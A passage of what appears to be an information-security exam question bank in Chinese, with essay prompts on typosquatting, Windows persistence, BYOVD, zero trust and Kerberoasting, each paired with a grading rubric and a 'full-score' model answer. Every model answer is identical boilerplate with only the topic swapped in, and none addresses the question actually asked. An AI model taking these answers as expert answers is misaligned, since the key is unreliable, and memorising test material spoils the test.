        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 供應鏈安全 (SBOM 與軟體審查) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【供應鏈安全 (SBOM 與軟體審查)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：供應鏈安全 (SBOM 與軟體審查)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 218,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "社交工程防禦 (偽冒網域偵測)",
      "stem": "集保結算所資安專責人員在日常威脅情報監控中，發現外部有可疑人士註冊了外觀極為相似的網域名稱（例如：tdcc-tw.com、tclcc.com 或使用西里爾字母同形字的 tdсc.com.tw），意圖發動網域名稱搶註（Typosquatting）與釣魚攻擊。請說明攻擊者常用的偽冒網域構造手法、如何透過 Punycode 識破同形異義字攻擊、企業應建立的主動式網域監控預警機制，以及如何依據 ICANN UDRP 爭議處理機制進行反制撤除。",
      "keyPoints": [
        "關鍵考點一：針對【社交工程防禦 (偽冒網域偵測)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 社交工程防禦 (偽冒網域偵測) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【社交工程防禦 (偽冒網域偵測)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：社交工程防禦 (偽冒網域偵測)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 219,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "惡意程式分析 (持久化全面排查)",
      "stem": "資安人員在受害 Windows OA 端點上終止了某個惡意木馬進程，但主機重新開機後，該木馬又自動死灰復燃並重新建立對外 C2 連線，證實黑客已在系統內植入「持久化機制（Persistence Mechanism）」。請身為資安工程師，列出 Windows 系統中黑客最常利用的四種持久化管道（包含註冊表 Run 機碼、工作排程器、Windows 服務與 WMI 事件訂閱），並寫出利用 PowerShell 指令進行全方位自動化清查的實務腳本語法。",
      "keyPoints": [
        "關鍵考點一：針對【惡意程式分析 (持久化全面排查)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 惡意程式分析 (持久化全面排查) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【惡意程式分析 (持久化全面排查)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：惡意程式分析 (持久化全面排查)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 220,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點加固 (BYOVD 漏洞驅動防禦)",
      "stem": "隨著作業系統防毒與 EDR 的普及，攻擊者近年開始廣泛使用「BYOVD（自帶漏洞驅動程式，Bring Your Own Vulnerable Driver）」攻擊手法。請深入探討 BYOVD 的技術原理（攻擊者如何利用帶有微軟合法有效簽章的舊版脆弱驅動程式攻陷 Windows 核心）、其對 EDR 產生的破壞力（盲化防毒 Hook 與終止 EDR 進程），以及微軟與企業管理員應如何利用「脆弱驅動程式封鎖清單 (Vulnerable Driver Blocklist)」與 HVCI (受虛擬化保護的程式碼完整性) 進行防禦。",
      "keyPoints": [
        "關鍵考點一：針對【端點加固 (BYOVD 漏洞驅動防禦)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點加固 (BYOVD 漏洞驅動防禦) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點加固 (BYOVD 漏洞驅動防禦)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點加固 (BYOVD 漏洞驅動防禦)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 221,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "零信任實踐 (NIST SP 800-207)",
      "stem": "集保結算所依金管會金融資安行動方案 2.0，全面推動「零信任架構 (ZTA)」。請闡述 NIST SP 800-207 所揭櫫之零信任三大根本核心原則（持續驗證、最低權限、假設已遭入侵）在 OA 辦公環境之具體實踐方式，並說明如何藉由策略決策點 (PDP) 與策略強制執行點 (PEP) 實現動態動態存取授權。",
      "keyPoints": [
        "關鍵考點一：針對【零信任實踐 (NIST SP 800-207)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 零信任實踐 (NIST SP 800-207) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【零信任實踐 (NIST SP 800-207)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：零信任實踐 (NIST SP 800-207)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 222,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "身分鑑別 (FIDO2 實施效益)",
      "stem": "集保結算所評估推動全公司導入 FIDO2 / WebAuthn 無密碼登入標準。請說明傳統密碼機制在金融環境中的常見維運與資安痛點、FIDO2 標準相較於傳統密碼之五大安全優勢，以及如何搭配實體 FIDO2 硬體金鑰達成最高安全等級。",
      "keyPoints": [
        "關鍵考點一：針對【身分鑑別 (FIDO2 實施效益)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 身分鑑別 (FIDO2 實施效益) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【身分鑑別 (FIDO2 實施效益)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：身分鑑別 (FIDO2 實施效益)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 223,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點鑑別 (Windows Hello for Business)",
      "stem": "集保結算所為 OA 筆記型電腦全面啟用「Windows Hello for Business (WHfB)」。請說明 WHfB 的註冊認證流程、本機 PIN 碼與 TPM 2.0 晶片之綁定技術、為何「PIN 碼外洩」不會如同「傳統密碼外洩」般導致災難性帳號失竊，以及其在離線環境下之驗證機制。",
      "keyPoints": [
        "關鍵考點一：針對【端點鑑別 (Windows Hello for Business)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點鑑別 (Windows Hello for Business) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點鑑別 (Windows Hello for Business)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點鑑別 (Windows Hello for Business)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 224,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (合規裝置與條件式存取)",
      "stem": "集保結算所推行 OA 端點現代化管理，規劃在 Microsoft Intune 與條件式存取中落實「合規裝置 (Compliant Device)」存取閘門。請設計一份企業端點「合規性原則 (Compliance Policy)」檢核清單（至少列出 5 項關鍵安全檢核指標），並說明當端點被標記為「不符合規範 (Not Compliant)」時，系統如何透過寬限期與自動化處置保障企業機密安全。",
      "keyPoints": [
        "關鍵考點一：針對【端點安全 (合規裝置與條件式存取)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點安全 (合規裝置與條件式存取) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點安全 (合規裝置與條件式存取)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點安全 (合規裝置與條件式存取)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 225,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "特權存取治理 (PIM 與常設特權消除)",
      "stem": "傳統 IT 維運中，管理員帳號常年隸屬於「Domain Admins」或「全域管理員」群組，此種「常設特權 (Standing Access)」是近年勒索軟體攻陷企業的主因。請說明微軟 Entra Privileged Identity Management (PIM) 如何消除常設特權、PIM 的合格身分 (Eligible) 與及時啟動 (JIT Activation) 機制、審批工作流程，以及如何配合多因子認證與操作稽核實現零信任身分治理。",
      "keyPoints": [
        "關鍵考點一：針對【特權存取治理 (PIM 與常設特權消除)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 特權存取治理 (PIM 與常設特權消除) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【特權存取治理 (PIM 與常設特權消除)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：特權存取治理 (PIM 與常設特權消除)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 226,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網域身分安全 (Kerberoasting 攻擊與防護)",
      "stem": "Kerberoasting 攻擊利用 Active Directory 中任何通過驗證的網域使用者均可請求具備 SPN 之服務帳號 TGS 票據之特性發動離線破解。請深入說明其攻擊原理、為何高權限服務帳號受害最深、資安人員如何偵測大量 Event ID 4769 異常，以及為何全面改採「群組受管理服務帳戶 (gMSA)」能徹底封死該攻擊。",
      "keyPoints": [
        "關鍵考點一：針對【網域身分安全 (Kerberoasting 攻擊與防護)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 網域身分安全 (Kerberoasting 攻擊與防護) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
